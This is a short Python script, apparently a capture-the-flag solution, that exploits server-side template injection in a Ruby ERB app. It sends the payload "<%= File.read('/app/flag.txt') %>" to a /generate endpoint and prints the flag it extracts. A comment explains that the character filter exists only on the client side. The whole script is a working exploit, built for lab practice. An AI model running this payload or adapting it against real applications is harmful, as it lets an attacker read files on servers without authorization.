# Ruby ERB SSTI: the special-char filter is client-side only
import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
body = urllib.request.urlopen(base + '/generate', urllib.parse.urlencode({'sentence': "<%= File.read('/app/flag.txt') %>", 'number': '1'}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:400])
print(m.group(0))
